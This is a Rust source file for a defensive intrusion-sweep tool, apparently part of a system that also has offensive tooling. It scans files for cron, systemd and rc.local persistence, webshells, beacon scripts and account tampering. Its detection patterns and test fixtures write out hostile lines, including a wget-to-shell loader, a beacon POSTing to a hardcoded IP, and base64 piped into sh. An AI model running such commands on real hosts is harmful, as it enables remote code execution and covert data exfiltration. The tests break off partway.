use crate::ctx::ToolCtx;
use crate::registry::{Tool, ToolOutput};
use regex::Regex;
use serde_json::{Value, json};
use std::collections::{BTreeMap, HashSet};
use std::path::{Path, PathBuf};
use std::sync::OnceLock;

const MAX_FILE_BYTES: u64 = 400 * 1024;
const SHALLOW_FILE_CAP: usize = 400;
const DEEP_FILE_CAP: usize = 3000;
const SHALLOW_DEPTH: usize = 3;
const DEEP_DEPTH: usize = 16;
const SNIPPET_MAX_CHARS: usize = 240;
const FINDING_CAP: usize = 500;
const RECENT_SECS: u64 = 30 * 24 * 3600;
const SKIP_DIRS: &[&str] = &[".git", "target", "node_modules", "vendor"];

pub const CLASSES: &[&str] = &[
    "persistence",
    "beacon-tell",
    "webshell",
    "c2-script",
    "staging",
    "account-tamper",
];

const TEMP_COMPS: &[&str] = &["tmp", "temp", ".cache", "shm"];
const WEBROOT_COMPS: &[&str] = &[
    "public_html",
    "htdocs",
    "www",
    "webroot",
    "html",
    "httpdocs",
    "web",
];
const UPLOAD_COMPS: &[&str] = &[
    "aspnet_client",
    "uploads",
    "upload",
    "media",
    "iconfont",
    "images",
    "static",
    "assets",
    "files",
    "download",
    "downloads",
];
const SHELL_OK: &[&str] = &[
    "/bin/bash",
    "/bin/sh",
    "/usr/bin/bash",
    "/usr/bin/sh",
    "/bin/zsh",
    "/usr/bin/zsh",
    "/bin/dash",
    "/bin/fish",
    "/usr/bin/fish",
    "/bin/ksh",
    "/bin/tcsh",
    "/bin/csh",
];
const WEB_EXT: &[&str] = &[
    "php", "phtml", "php5", "php7", "asp", "aspx", "asax", "ashx", "asmx", "jsp", "jspx",
];
const ASPX_EXT: &[&str] = &["aspx", "asax", "ashx", "asmx"];
const EXEC_TOKENS: &[&str] = &[
    "eval(",
    "base64_decode",
    "system(",
    "shell_exec",
    "passthru(",
    "assert(",
    ".Execute(",
    "Runtime.getRuntime",
];

#[derive(Debug, Clone)]
pub struct Finding {
    pub class: &'static str,
    pub severity: &'static str,
    pub title: String,
    pub file: String,
    pub line: usize,
    pub matched_snippet: String,
    pub why: String,
    pub fix_hint: String,
}

impl Finding {
    fn to_json(&self, id: usize) -> Value {
        json!({
            "id": format!("IS-{id:03}"),
            "class": self.class,
            "severity": self.severity,
            "title": self.title,
            "file": self.file,
            "line": self.line,
            "matched_snippet": self.matched_snippet,
            "why": self.why,
            "fix_hint": self.fix_hint,
        })
    }
}

fn snippet_of(lines: &[&str], idx: usize) -> String {
    if lines.is_empty() || idx >= lines.len() {
        return String::new();
    }
    let mut s = lines[idx].trim_end().to_string();
    if idx + 1 < lines.len() {
        s.push('\n');
        s.push_str(lines[idx + 1].trim_end());
    }
    if s.chars().count() > SNIPPET_MAX_CHARS {
        let cut: String = s.chars().take(SNIPPET_MAX_CHARS).collect();
        return format!("{cut}…");
    }
    s
}

#[allow(clippy::too_many_arguments)]
fn push(
    out: &mut Vec<Finding>,
    class: &'static str,
    severity: &'static str,
    title: impl Into<String>,
    file: &str,
    line_no: usize,
    lines: &[&str],
    why: impl Into<String>,
    fix_hint: impl Into<String>,
) {
    out.push(Finding {
        class,
        severity,
        title: title.into(),
        file: file.to_string(),
        line: line_no,
        matched_snippet: snippet_of(lines, line_no.saturating_sub(1)),
        why: why.into(),
        fix_hint: fix_hint.into(),
    });
}

fn cron_field() -> &'static Regex {
    static CELL: OnceLock<Regex> = OnceLock::new();
    CELL.get_or_init(|| Regex::new(r"^[0-9*\/,-]+$").unwrap())
}

fn ipv4() -> &'static Regex {
    static CELL: OnceLock<Regex> = OnceLock::new();
    CELL.get_or_init(|| Regex::new(r"\b(?:[0-9]{1,3}\.){3}[0-9]{1,3}\b").unwrap())
}

fn odd_temp(s: &str) -> bool {
    s.contains("/tmp") || s.contains("/dev/shm") || s.contains("/var/tmp")
}

fn odd_home(s: &str) -> bool {
    s.contains("$HOME") || s.contains("~/") || s.contains("/home/")
}

fn pipes_into_shell(s: &str) -> bool {
    s.split('|').skip(1).any(|seg| {
        let seg = seg
            .trim()
            .trim_start_matches("/bin/")
            .trim_start_matches("/usr/bin/");
        seg.starts_with("sh") || seg.starts_with("bash")
    })
}

fn has_comp(rel: &str, names: &[&str]) -> bool {
    rel.split('/')
        .any(|c| names.iter().any(|n| c.eq_ignore_ascii_case(n)))
}

fn ext_of(name: &str) -> Option<String> {
    let (stem, ext) = name.rsplit_once('.')?;
    if stem.is_empty() {
        return None;
    }
    Some(ext.to_ascii_lowercase())
}

fn modified_recently(path: &Path) -> bool {
    let Ok(meta) = std::fs::metadata(path) else {
        return false;
    };
    let Ok(modified) = meta.modified() else {
        return false;
    };
    let Ok(age) = modified.elapsed() else {
        return false;
    };
    age.as_secs() < RECENT_SECS
}

fn cron_command(line: &str) -> Option<String> {
    let t = line.trim();
    if t.is_empty() || t.starts_with('#') {
        return None;
    }
    if let Some(rest) = t.strip_prefix('@') {
        return rest
            .split_once(char::is_whitespace)
            .map(|(_, cmd)| cmd.trim().to_string());
    }
    let fields: Vec<&str> = t.split_whitespace().collect();
    if fields.len() < 6 || !fields[..5].iter().all(|f| cron_field().is_match(f)) {
        return None;
    }
    Some(fields[5..].join(" "))
}

fn scan_persistence(rel: &str, name: &str, lines: &[&str], recent: bool, out: &mut Vec<Finding>) {
    let cron_gate = name.contains("cron")
        || has_comp(
            rel,
            &["cron.d", "cron.daily", "cron.hourly", "cron.weekly", "cron.monthly"],
        );
    if cron_gate {
        for (i, raw) in lines.iter().enumerate() {
            let Some(cmd) = cron_command(raw) else {
                continue;
            };
            if odd_temp(&cmd) {
                push(
                    out,
                    "persistence",
                    "high",
                    "cron entry runs from a temp path",
                    rel,
                    i + 1,
                    lines,
                    "cron lines that execute from /tmp or /dev/shm are the classic persistence slot for staged payloads; those paths are world-writable and unsigned.",
                    "point the entry at a root-owned path under /usr/local, then review the referenced file in the temp dir",
                );
            } else if odd_home(&cmd) {
                push(
                    out,
                    "persistence",
                    "medium",
                    "cron entry runs from a user-writable path",
                    rel,
                    i + 1,
                    lines,
                    "cron jobs executing from $HOME or /home run with that account's privileges and can be rewritten by anything that compromises the user.",
                    "move the job into a root-owned path and drop the writable-home reference",
                );
            }
        }
    }
    if name.ends_with(".service") || name.ends_with(".timer") {
        for (i, raw) in lines.iter().enumerate() {
            let t = raw.trim();
            let Some(eq) = t.find('=') else {
                continue;
            };
            let key = &t[..eq];
            if !(key == "ExecStart" || key == "ExecStartPre" || key == "ExecStartPost") {
                continue;
            }
            let val = &t[eq + 1..];
            if odd_temp(val) {
                push(
                    out,
                    "persistence",
                    "high",
                    "systemd unit ExecStart runs from a temp path",
                    rel,
                    i + 1,
                    lines,
                    "an ExecStart under /tmp or /dev/shm re-runs attacker-controlled bytes at every boot or timer tick.",
                    "move the payload into a root-owned location and point ExecStart at it",
                );
            } else if odd_home(val) {
                push(
                    out,
                    "persistence",
                    "medium",
                    "systemd unit ExecStart runs from a user-writable path",
                    rel,
                    i + 1,
                    lines,
                    "a user-unit ExecStart under $HOME keeps running whatever binary sits there; a compromised account can swap it silently.",
                    "confirm the referenced binary is expected and signed, or relocate the unit payload",
                );
            }
            if (val.contains("curl") || val.contains("wget")) && pipes_into_shell(val) {
                push(
                    out,
                    "persistence",
                    "high",
                    "systemd unit pipes a downloader into a shell",
                    rel,
                    i + 1,
                    lines,
                    "curl/wget piped straight into sh turns the unit into a remote loader: whatever the URL serves runs at boot with no review.",
                    "download to a checked location first, then execute a pinned file",
                );
            }
        }
    }
    if name == "rc.local" {
        for (i, raw) in lines.iter().enumerate() {
            let t = raw.trim();
            if t.starts_with('#') || t.starts_with("exit") {
                continue;
            }
            if odd_temp(t) {
                push(
                    out,
                    "persistence",
                    "high",
                    "rc.local addition runs from a temp path",
                    rel,
                    i + 1,
                    lines,
                    "rc.local commands run as root on every boot; a temp-path entry there is reboot-surviving persistence with no unit file to audit.",
                    "review the referenced file and move the command into a managed unit or init script",
                );
            } else if odd_home(t) {
                push(
                    out,
                    "persistence",
                    "medium",
                    "rc.local addition runs from a user-writable path",
                    rel,
                    i + 1,
                    lines,
                    "rc.local executing from $HOME or /home gives that account a root-run hook on every boot.",
                    "confirm the referenced script is expected, then relocate it to a root-owned path",
                );
            }
            if (t.contains("curl") || t.contains("wget") || t.contains("base64"))
                && pipes_into_shell(t)
            {
                push(
                    out,
                    "persistence",
                    "high",
                    "rc.local pipes a downloader into a shell",
                    rel,
                    i + 1,
                    lines,
                    "a downloader piped into sh from rc.local fetches and executes fresh bytes as root at every boot.",
                    "download to a verified file and execute it explicitly instead",
                );
            }
        }
    }
    if name == "authorized_keys" && recent {
        for (i, raw) in lines.iter().enumerate() {
            let t = raw.trim();
            if t.is_empty() || t.starts_with('#') {
                continue;
            }
            let fields: Vec<&str> = t.split_whitespace().collect();
            let nonstandard = match fields.len() {
                0 | 1 => false,
                2 => true,
                _ => !fields[fields.len() - 1].contains('@'),
            };
            if nonstandard {
                push(
                    out,
                    "persistence",
                    "medium",
                    "authorized_keys entry with a missing or non-standard key comment",
                    rel,
                    i + 1,
                    lines,
                    "the file was modified recently and this key carries no user@host comment, the shape of a key added by a session script rather than by a person.",
                    "confirm the key with its owner, remove it if unknown, and check shell history around the file mtime",
                );
            }
        }
    }
    let profile_gate = matches!(
        name,
        "profile" | ".profile" | ".bash_profile" | ".bashrc" | ".zshrc" | ".zprofile" | "environment"
    ) || has_comp(rel, &["profile.d"]);
    if profile_gate {
        for (i, raw) in lines.iter().enumerate() {
            let t = raw.trim();
            if !t.starts_with('#') && t.contains("LD_PRELOAD") && t.contains('=') {
                push(
                    out,
                    "persistence",
                    "high",
                    "LD_PRELOAD shim set in a shell profile",
                    rel,
                    i + 1,
                    lines,
                    "LD_PRELOAD injects a shared object into every process the profile spawns; planted shims here hook passwords and traffic invisibly.",
                    "verify the referenced .so belongs to a known package and remove the assignment if it does not",
                );
            }
        }
    }
    if has_comp(rel, &["atjobs", "atspool", "at-spool"]) {
        push(
            out,
            "persistence",
            "medium",
            "at-job spool file present",
            rel,
            1,
            lines,
            "queued at-jobs run once and then vanish from history, a one-shot persistence slot a scheduled sweep never revisits.",
            "read the spooled command with at -c and remove unknown jobs",
        );
    }
}

fn scan_beacon(rel: &str, name: &str, lines: &[&str], out: &mut Vec<Finding>) {
    for (i, raw) in lines.iter().enumerate() {
        let t = raw.trim();
        if t.is_empty() || t.starts_with('#') {
            continue;
        }
        let lower = t.to_ascii_lowercase();
        if (lower.contains("curl") || lower.contains("wget"))
            && (lower.contains("-x post")
                || lower.contains("--post-data")
                || lower.contains("--post-file")
                || lower.contains("--method=post"))
            && ipv4().is_match(t)
        {
            push(
                out,
                "beacon-tell",
                "medium",
                "periodic-style POST to a hardcoded IP",
                rel,
                i + 1,
                lines,
                "curl/wget POSTs to a literal IP are the outbound half of a check-in beacon; the fixed address is the collector.",
                "identify the IP from flow logs, confirm the owning process, and block or sinkhole it pending review",
            );
        }
        if lower.contains("base64")
            && (lower.contains("-d") || lower.contains("--decode"))
            && pipes_into_shell(t)
        {
            push(
                out,
                "beacon-tell",
                "high",
                "base64 payload piped straight into a shell",
                rel,
                i + 1,
                lines,
                "decoding base64 into sh executes bytes no one has read; it is the standard dropper shape for second-stage payloads.",
                "decode to a file, inspect it, and run it explicitly instead of piping",
            );
        }
        let detached = ((t.contains("setsid") || t.contains("nohup")) && t.ends_with('&'))
            || t.contains("disown");
        if detached {
            push(
                out,
                "beacon-tell",
                "medium",
                "detached background launch survives its parent",
                rel,
                i + 1,
                lines,
                "setsid/nohup plus a backgrounded start detaches the child from the session leader; once the launcher exits, nothing is left to attribute or signal the process group.",
                "find the detached pid and trace its parent-exit pattern back to the launching script",
            );
        }
    }
    if matches!(name, "pending" | "sent" | "results") && has_comp(rel, TEMP_COMPS) {
        push(
            out,
            "beacon-tell",
            "medium",
            "beacon-style job spool file in a cache or temp dir",
            rel,
            1,
            lines,
            "pending/sent/results files under a cache or temp path are a tasking spool: a sleeper reads pending, runs the job, and posts results back.",
            "diff the spool contents against known job output and hunt the process that drains it",
        );
    }
}

fn scan_webshell(rel: &str, name: &str, text: &str, lines: &[&str], out: &mut Vec<Finding>) {
    let ext = ext_of(name);
    let in_upload = has_comp(rel, UPLOAD_COMPS);
    let in_webroot = has_comp(rel, WEBROOT_COMPS);
    let aspx_family = matches!(ext.as_deref(), Some(e) if ASPX_EXT.contains(&e));
    if aspx_family && (in_upload || in_webroot) {
        let (title, why) = if has_comp(rel, &["aspnet_client"]) {
            (
                "aspx handler planted under aspnet_client (CVE-2026-48908 ITW pattern)",
                "aspnet_client is a static browser-assets directory that IIS serves but nothing deploys executable handlers into; a live .aspx there is the exact plant site of the CVE-2026-48908 in-the-wild shells.",
            )
        } else {
            (
                "unexpected .aspx handler under a webroot or upload/static dir",
                "executable ASP.NET handlers do not belong among static upload and asset directories; shells planted there are reachable directly by URL.",
            )
        };
        push(
            out,
            "webshell",
            "high",
            title,
            rel,
            1,
            lines,
            why,
            "review the handler by hand, compare it against the deployed app inventory, and pull the file for analysis",
        );
        return;
    }
    let script_ext = matches!(ext.as_deref(), Some(e) if WEB_EXT.contains(&e) && !ASPX_EXT.contains(&e));
    if !script_ext || !in_upload {
        return;
    }
    let input_y = text.contains("$_POST")
        || text.contains("$_REQUEST")
        || text.contains("$_GET")
        || text.contains("Request.Form")
        || text.contains("Request[")
        || text.contains("request.getParameter");
    let exec_y = EXEC_TOKENS.iter().any(|tok| text.contains(tok));
    if input_y && exec_y {
        let line_no = lines
            .iter()
            .position(|l| EXEC_TOKENS.iter().any(|tok| l.contains(tok)))
            .map(|i| i + 1)
            .unwrap_or(1);
        let title = if lines.len() <= 3 {
            "one-liner webshell in an upload/static dir"
        } else {
            "webshell-style input-to-exec handler in an upload/static dir"
        };
        push(
            out,
            "webshell",
            "high",
            title,
            rel,
            line_no,
            lines,
            "request parameters flow into eval/system/shell-exec inside a directory the web server can write; that is a remote command endpoint under an attacker-chosen name.",
            "move the file out of the upload dir, review it by hand, and forbid script execution in upload dirs",
        );
    }
    if text.contains("move_uploaded_file") || (text.contains("opendir") && text.contains("$_FILES"))
    {
        push(
            out,
            "webshell",
            "medium",
            "file-manager upload handler in an upload/static dir",
            rel,
            1,
            lines,
            "a script that lists directories and accepts uploaded files is a dropper-and-browser combo: it lands payloads and walks the webroot on demand.",
            "confirm the file manager is a deployed app feature; if not, remove it and audit files it may have dropped",
        );
    }
}

fn scan_c2(rel: &str, name: &str, text: &str, lines: &[&str], out: &mut Vec<Finding>) {
    let ext = ext_of(name);
    let py_loop = matches!(ext.as_deref(), Some("py"))
        && text.contains("socket.socket")
        && (text.contains("while True") || text.contains("while 1"));
    for (i, raw) in lines.iter().enumerate() {
        let t = raw.trim();
        if t.is_empty() || t.starts_with('#') {
            continue;
        }
        if t.contains("/dev/tcp/") {
            push(
                out,
                "c2-script",
                "medium",
                "script opens a raw socket through bash /dev/tcp",
                rel,
                i + 1,
                lines,
                "redirecting a file descriptor into /dev/tcp/IP/PORT is bash's built-in reverse connect; it leaves no netcat or python process name to spot.",
                "correlate the destination with flow logs and review the script that opened it",
            );
        }
        if py_loop && t.contains(".connect(") {
            push(
                out,
                "c2-script",
                "medium",
                "python socket connect loop",
                rel,
                i + 1,
                lines,
                "a socket.socket created inside a while-True connect loop is a hand-rolled check-in or relay client: it reconnects forever by design.",
                "map the connect target and loop interval, then compare against the deployed software inventory",
            );
        }
        if t.contains("sleep")
            && (t.contains("RANDOM") || t.contains("rand(") || t.contains("jitter"))
        {
            push(
                out,
                "c2-script",
                "low",
                "sleep loop with randomized jitter",
                rel,
                i + 1,
                lines,
                "adding RANDOM to a sleep inside a retry or send loop is jitter: it flattens the periodic traffic pattern that beacon hunting relies on.",
                "baseline the host's outbound periodicity and inspect the script owning the loop",
            );
        }
        if t.contains("dns.google")
            || t.contains("cloudflare-dns.com")
            || t.contains("1.1.1.1/dns-query")
            || t.contains("dns.quad9.net")
            || t.contains("9.9.9.9/dns-query")
            || t.contains("https://doh.")
        {
            push(
                out,
                "c2-script",
                "medium",
                "DNS-over-HTTPS endpoint hardcoded in a script",
                rel,
                i + 1,
                lines,
                "scripts resolving through DoH bypass the local resolver and its logging, the standard way to hide C2 lookups from passive DNS monitoring.",
                "compare the queried names against known-good inventory and force scripts through the local resolver",
            );
        }
    }
}

fn scan_staging(rel: &str, name: &str, lines: &[&str], recent: bool, out: &mut Vec<Finding>) {
    let lower = name.to_ascii_lowercase();
    let ext = ext_of(name);
    let archive_name = lower.contains("backup")
        || lower.contains("export")
        || lower.contains("dump")
        || lower.contains("archive");
    let archive_ext = matches!(
        ext.as_deref(),
        Some("zip" | "tar" | "gz" | "tgz" | "bz2" | "xz" | "7z" | "rar")
    );
    if archive_name && archive_ext && has_comp(rel, TEMP_COMPS) && recent {
        push(
            out,
            "staging",
            "medium",
            "fresh backup/export archive staged in a temp location",
            rel,
            1,
            lines,
            "a compressed collection-named archive created in the last 30 days under a tmp/cache path is exfil waiting for pickup; staging archives are how documents leave in one transfer.",
            "inspect the archive contents and the process that wrote it; keep legitimate backups in a root-owned backup path",
        );
    }
    let dump_ext = matches!(
        ext.as_deref(),
        Some("sql" | "sqlite" | "sqlite3" | "dump")
    ) || lower.ends_with(".sql.gz");
    if dump_ext && has_comp(rel, WEBROOT_COMPS) {
        push(
            out,
            "staging",
            "medium",
            "database dump file inside a web-accessible directory",
            rel,
            1,
            lines,
            "a .sql or .sqlite dump under a webroot is downloadable by URL; dumps are the highest-value single file an intruder leaves where the web server can serve it.",
            "move the dump out of the webroot and deny serving of database extensions",
        );
    }
    if name == ".env" && has_comp(rel, WEBROOT_COMPS) {
        push(
            out,
            "staging",
            "high",
            ".env secrets file exposed inside a webroot",
            rel,
            1,
            lines,
            "an .env file copied into a webroot hands over app secrets and database credentials to anyone who guesses the URL; it is a collection step, not an accident of layout.",
            "move the file out of the webroot, rotate the exposed credentials, and check access logs for fetches",
        );
    }
}

fn scan_accounts(rel: &str, name: &str, lines: &[&str], out: &mut Vec<Finding>) {
    if name == "passwd" {
        for (i, raw) in lines.iter().enumerate() {
            let t = raw.trim_end();
            if t.is_empty() || t.starts_with('#') {
                continue;
            }
            let parts: Vec<&str> = t.split(':').collect();
            if parts.len() < 7 {
                continue;
            }
            let Ok(uid) = parts[2].parse::<u32>() else {
                continue;
            };
            if !(1000..65534).contains(&uid) {
                continue;
            }
            let home = parts[5];
            let shell = parts[6];
            if home.contains("/tmp") || home.contains("/dev/shm") {
                push(
                    out,
                    "account-tamper",
                    "high",
                    "interactive account with a home directory in a temp location",
                    rel,
                    i + 1,
                    lines,
                    "a uid>=1000 account whose home sits in /tmp or /dev/shm is the shape of an attacker-added service user: disposable, hidden among temp files, gone on reboot.",
                    "verify the account against your user inventory and lock or remove unknown ones",
                );
            } else if !shell.is_empty()
                && !shell.contains("nologin")
                && !shell.contains("false")
                && !shell.contains("sync")
                && !SHELL_OK.contains(&shell)
            {
                push(
                    out,
                    "account-tamper",
                    "medium",
                    "uid>=1000 account with an unusual login shell",
                    rel,
                    i + 1,
                    lines,
                    "a non-standard shell on a human-uid account can be a wrapper binary that logs credentials or a direct route around shell restrictions.",
                    "confirm the shell binary with the account owner and replace it with a standard shell",
                );
            }
        }
    }
    if has_comp(rel, &["sudoers.d"]) {
        for (i, raw) in lines.iter().enumerate() {
            let t = raw.trim();
            if t.is_empty() || t.starts_with('#') || t.starts_with('%') {
                continue;
            }
            if t.contains("NOPASSWD") {
                push(
                    out,
                    "account-tamper",
                    "high",
                    "per-user NOPASSWD sudo grant",
                    rel,
                    i + 1,
                    lines,
                    "a NOPASSWD line for a named user in sudoers.d is the standard privilege backdoor: it survives reboots, is easy to write with a single echo, and rarely appears in change records.",
                    "verify the grant against your sudo policy and delete unknown sudoers.d fragments",
                );
            }
        }
    }
    if has_comp(rel, &["pam.d"]) || name.starts_with("common-") {
        for (i, raw) in lines.iter().enumerate() {
            let t = raw.trim();
            if t.starts_with('#') {
                continue;
            }
            if t.contains("pam_exec.so") || t.contains("pam_permit.so") {
                push(
                    out,
                    "account-tamper",
                    "high",
                    "PAM hook added (pam_exec or pam_permit)",
                    rel,
                    i + 1,
                    lines,
                    "pam_exec runs an arbitrary binary during authentication and pam_permit accepts any credentials; both are the classic authentication-bypass implants.",
                    "compare the pam stack against the package default and remove unknown hook lines",
                );
            }
        }
    }
}

fn confine_root(path: &str, ctx: &ToolCtx) -> anyhow::Result<PathBuf> {
    if path.len() > 1_024 || path.contains('\n') || path.contains('\0') {
        anyhow::bail!("target path is too long or contains control characters");
    }
    let p = PathBuf::from(path);
    if !p.is_dir() {
        anyhow::bail!("target {} is not a directory", p.display());
    }
    let canon = p.canonicalize()?;
    let root_canon = ctx
        .config
        .paths
        .root
        .canonicalize()
        .unwrap_or_else(|_| ctx.config.paths.root.clone());
    let tools_canon = ctx
        .config
        .tools_dir
        .canonicalize()
        .unwrap_or_else(|_| ctx.config.tools_dir.clone());
    if !canon.starts_with(&tools_canon) && !canon.starts_with(&root_canon) {
        anyhow::bail!("target must live under the tools dir or the data root: {path}");
    }
    Ok(canon)
}

fn collect_files(root: &Path, deep: bool) -> (Vec<PathBuf>, bool) {
    let max_depth = if deep { DEEP_DEPTH } else { SHALLOW_DEPTH };
    let cap = if deep {
        DEEP_FILE_CAP
    } else {
        SHALLOW_FILE_CAP
    };
    let mut stack = vec![(root.to_path_buf(), 0usize)];
    let mut files: Vec<PathBuf> = Vec::new();
    let mut truncated = false;
    while let Some((dir, depth)) = stack.pop() {
        let Ok(entries) = std::fs::read_dir(&dir) else {
            continue;
        };
        for entry in entries.flatten() {
            let path = entry.path();
            let name = entry.file_name().to_string_lossy().to_string();
            if path.is_dir() {
                if SKIP_DIRS.contains(&name.as_str()) {
                    continue;
                }
                if depth < max_depth {
                    stack.push((path, depth + 1));
                }
            } else {
                if files.len() >= cap {
                    truncated = true;
                    return (files, truncated);
                }
                files.push(path);
            }
        }
    }
    files.sort();
    (files, truncated)
}

pub struct IntrusionSweep;

impl Tool for IntrusionSweep {
    fn name(&self) -> &'static str {
        "intrusion_sweep"
    }

    fn description(&self) -> &'static str {
        "Deterministic defense-side intrusion detector over a local directory tree (read-only). \
         The mirror of Lantern's own offensive tooling: it hunts the traces a beacon, dropper or \
         stager leaves when someone else runs the same playbook against this operator's host. \
         Layers: (1) persistence hunters - cron and at jobs from temp or user-writable paths, \
         systemd unit/timer ExecStart into temp/home or a downloader piped to shell, rc.local \
         additions, recently touched authorized_keys with non-standard key comments, LD_PRELOAD \
         in shell profiles; (2) beacon-tell patterns - curl/wget POST to a hardcoded IP, \
         pending/sent/results job spools in cache or temp dirs, setsid/nohup parent-exit \
         launches, base64 piped into sh; (3) webshell fingerprints - PHP/ASP/JSP handlers with \
         input-to-exec in upload/static dirs, one-liner shells, file managers, unexpected .aspx \
         under webroots and aspnet_client per the CVE-2026-48908 in-the-wild pattern; (4) \
         C2-traffic script patterns - /dev/tcp sockets, python connect loops, sleep-jitter \
         loops, DNS-over-HTTPS from scripts; (5) data staging - fresh archives in temp dirs, \
         database dumps and .env files in webroots; (6) account tamper - uid>=1000 accounts \
         with odd shells or temp homes, per-user NOPASSWD sudoers, pam_exec/pam_permit hooks. \
         Every finding carries the technique class tag shared with the offensive tooling, so \
         each hit shows both sides of the same play. Precision-first: a clean tree yields zero \
         findings; house caps apply (3000 files deep / 400 shallow, 400 KB per file)."
    }

    fn parameters(&self) -> serde_json::Value {
        json!({
            "type": "object",
            "properties": {
                "path": {"type": "string", "description": "local directory to sweep (read-only), must be under the lantern data root or tools dir"},
                "deep": {"type": "boolean", "description": "deep=true scans 3000 files at depth 16; default scans 400 files at depth 3"}
            },
            "required": ["path"]
        })
    }

    fn execute<'a>(
        &'a self,
        input: serde_json::Value,
        ctx: &'a ToolCtx,
    ) -> crate::exec::BoxFutureTool<'a, anyhow::Result<ToolOutput>> {
        Box::pin(async move {
            let path = super::str_field(&input, "path")?;
            let root = confine_root(&path, ctx)?;
            let deep = input.get("deep").and_then(|v| v.as_bool()).unwrap_or(false);
            let (files, truncated) = collect_files(&root, deep);
            let mut findings: Vec<Finding> = Vec::new();
            let mut files_scanned = 0usize;
            let mut files_skipped_oversize = 0usize;
            for file in &files {
                let Ok(meta) = std::fs::metadata(file) else {
                    continue;
                };
                if meta.len() > MAX_FILE_BYTES {
                    files_skipped_oversize += 1;
                    continue;
                }
                let Ok(text) = std::fs::read_to_string(file) else {
                    continue;
                };
                files_scanned += 1;
                let rel = file
                    .strip_prefix(&root)
                    .unwrap_or(file)
                    .to_string_lossy()
                    .to_string();
                let name = file
                    .file_name()
                    .map(|n| n.to_string_lossy().to_string())
                    .unwrap_or_default();
                let lines: Vec<&str> = text.lines().collect();
                let recent = modified_recently(file);
                scan_persistence(&rel, &name, &lines, recent, &mut findings);
                scan_beacon(&rel, &name, &lines, &mut findings);
                scan_webshell(&rel, &name, &text, &lines, &mut findings);
                scan_c2(&rel, &name, &text, &lines, &mut findings);
                scan_staging(&rel, &name, &lines, recent, &mut findings);
                scan_accounts(&rel, &name, &lines, &mut findings);
            }
            findings.sort_by(|a, b| {
                (&a.file, a.line, a.class, &a.title).cmp(&(&b.file, b.line, b.class, &b.title))
            });
            let mut seen: HashSet<(String, usize, String)> = HashSet::new();
            let mut deduped: Vec<Finding> = Vec::new();
            for f in findings {
                let key = (f.file.clone(), f.line, f.title.clone());
                if seen.insert(key) {
                    deduped.push(f);
                }
            }
            deduped.truncate(FINDING_CAP);
            let mut by_class: BTreeMap<&'static str, usize> = BTreeMap::new();
            let mut by_severity: BTreeMap<&'static str, usize> = BTreeMap::new();
            for f in &deduped {
                *by_class.entry(f.class).or_insert(0) += 1;
                *by_severity.entry(f.severity).or_insert(0) += 1;
            }
            let classes_present: Vec<&'static str> = by_class.keys().copied().collect();
            let findings_json: Vec<Value> = deduped
                .iter()
                .enumerate()
                .map(|(i, f)| f.to_json(i + 1))
                .collect();
            let high = by_severity.get("high").copied().unwrap_or(0);
            let medium = by_severity.get("medium").copied().unwrap_or(0);
            let low = by_severity.get("low").copied().unwrap_or(0);
            let ok = deduped.is_empty();
            let class_str = if by_class.is_empty() {
                "no findings".to_string()
            } else {
                by_class
                    .iter()
                    .map(|(c, n)| format!("{c}={n}"))
                    .collect::<Vec<_>>()
                    .join(", ")
            };
            let summary = format!(
                "intrusion_sweep: scanned {files_scanned} file(s) under {} - {} finding(s) \
                 ({high} high, {medium} medium, {low} low) - {class_str}",
                root.display(),
                deduped.len()
            );
            let data = json!({
                "path": root.display().to_string(),
                "deep": deep,
                "files_scanned": files_scanned,
                "files_skipped_oversize": files_skipped_oversize,
                "truncated": truncated,
                "findings": findings_json,
                "classes_present": classes_present,
                "counts_by_class": by_class,
                "counts_by_severity": by_severity,
            });
            Ok(ToolOutput::new(summary, data, ok))
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::tools::test_ctx;

    fn write(root: &Path, rel: &str, contents: &str) {
        let p = root.join(rel);
        std::fs::create_dir_all(p.parent().unwrap()).unwrap();
        std::fs::write(p, contents).unwrap();
    }

    async fn run(ctx: &ToolCtx, root: &Path, deep: bool) -> ToolOutput {
        IntrusionSweep
            .execute(
                json!({"path": root.to_string_lossy().to_string(), "deep": deep}),
                ctx,
            )
            .await
            .unwrap()
    }

    fn findings(out: &ToolOutput) -> &Vec<Value> {
        out.data["findings"].as_array().unwrap()
    }

    fn classes(out: &ToolOutput) -> Vec<String> {
        out.data["classes_present"]
            .as_array()
            .unwrap()
            .iter()
            .map(|v| v.as_str().unwrap().to_string())
            .collect()
    }

    #[tokio::test]
    async fn flags_cron_and_systemd_persistence() {
        let ctx = test_ctx();
        let root = ctx.config.paths.root.join("sweep-persist");
        write(
            &root,
            "etc/cron.d/sys-sync",
            "*/15 * * * * root /tmp/.sys/collect.sh once\n0 2 * * * root /usr/local/sbin/nightly.sh\n",
        );
        write(
            &root,
            "home/dev/.config/systemd/user/upd.service",
            "[Service]\nExecStart=/home/dev/.cache/.lntn/beacon.sh loop\nRestart=always\n",
        );
        write(
            &root,
            "home/dev/.config/systemd/user/fetch.service",
            "[Service]\nExecStart=/bin/sh -c 'wget -qO- http://203.0.113.5/s|sh'\n",
        );
        let out = run(&ctx, &root, true).await;
        let fs = findings(&out);
        assert!(
            fs.iter()
                .any(|f| f["class"] == "persistence"
                    && f["severity"] == "high"
                    && f["file"].as_str().unwrap().contains("cron.d")
                    && f["matched_snippet"].as_str().unwrap().contains("/tmp")),
            "{fs:?}"
        );
        assert_eq!(
            fs.iter()
                .filter(|f| f["file"].as_str().unwrap().contains("cron.d"))
                .count(),
            1,
            "the well-behaved cron line must stay quiet"
        );
        assert!(
            fs.iter()
                .any(|f| f["class"] == "persistence"
                    && f["file"].as_str().unwrap().ends_with("upd.service")),
            "{fs:?}"
        );
        assert!(
            fs.iter().any(
                |f| f["class"] == "persistence"
                    && f["title"].as_str().unwrap().contains("downloader")
            ),
            "{fs:?}"
        );
    }

    #[tokio::test]
    async fn flags_beacon_tell_patterns() {
        let ctx = test_ctx();
        let root = ctx.config.paths.root.join("sweep-beacon");
        write(
            &root,
            "home/dev/.cache/.lntn/beacon.sh",
            "#!/bin/sh\nwhile true; do\n  curl -s -X POST --data \"$BODY\" http://203.0.113.9:7800/ingest || true\n  sleep $((60 + RANDOM % 60))\ndone\nsetsid \"$0\" loop &\necho aGFjaA== | base64 -d | sh\n",
        );
        write(&root, "home/dev/.cache/.lntn/pending", "");
        write(&root, "home/dev/.cache/.lntn/results", "");
        let out = run(&ctx, &root, true).await;
        let fs = findings(&out);
        assert!(classes(&out).contains(&"beacon-tell".to_string()), "{fs:?}");
        assert!(
            fs.iter()
                .any(|f| f["title"].as_str().unwrap().contains("hardcoded IP")),
            "{fs:?}"
